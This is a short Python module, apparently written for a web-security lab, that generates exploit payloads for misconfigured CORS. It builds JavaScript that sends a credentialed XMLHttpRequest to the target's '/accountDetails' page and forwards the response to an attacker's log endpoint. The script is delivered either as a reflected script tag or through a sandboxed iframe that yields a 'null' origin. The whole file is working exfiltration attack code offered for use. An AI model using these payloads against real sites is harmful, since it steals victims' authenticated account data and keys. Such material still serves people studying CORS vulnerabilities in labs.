from __future__ import annotations

from dataclasses import dataclass
from typing import Callable

_XHR = (
    "var xhr=new XMLHttpRequest();"
    "xhr.onload=function(){{location='{sink}?key='+encodeURIComponent(this.responseText)}};"
    "xhr.open('GET','{target}',true);"
    "xhr.withCredentials=true;"
    "xhr.send();"
)
_SCRIPT = "<script>{js}</script>"
_IFRAME = '<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="{doc}"></iframe>'


@dataclass
class Env:
    lab: str
    exploit: str
    session: str | None = None
    path: str = "/accountDetails"
    sink: str | None = None
    deliver: bool = True

    @property
    def target(self) -> str:
        return self.lab.rstrip("/") + self.path

    @property
    def log(self) -> str:
        return self.sink if self.sink is not None else self.exploit.rstrip("/") + "/log"


def exfil_js(env: Env) -> str:
    return _XHR.format(sink=env.log, target=env.target)


def _reflect(env: Env) -> str:
    return _SCRIPT.format(js=exfil_js(env))


def _null(env: Env) -> str:
    doc = _SCRIPT.format(js=exfil_js(env)).replace('"', "&quot;")
    return _IFRAME.format(doc=doc)


@dataclass
class Vector:
    name: str
    build: Callable[[Env], str]


REFLECT = Vector(
    "reflect",
    _reflect,
)
NULL = Vector(
    "null",
    _null,
)

CANDIDATES = [REFLECT, NULL]
BY_NAME = {v.name: v for v in CANDIDATES}
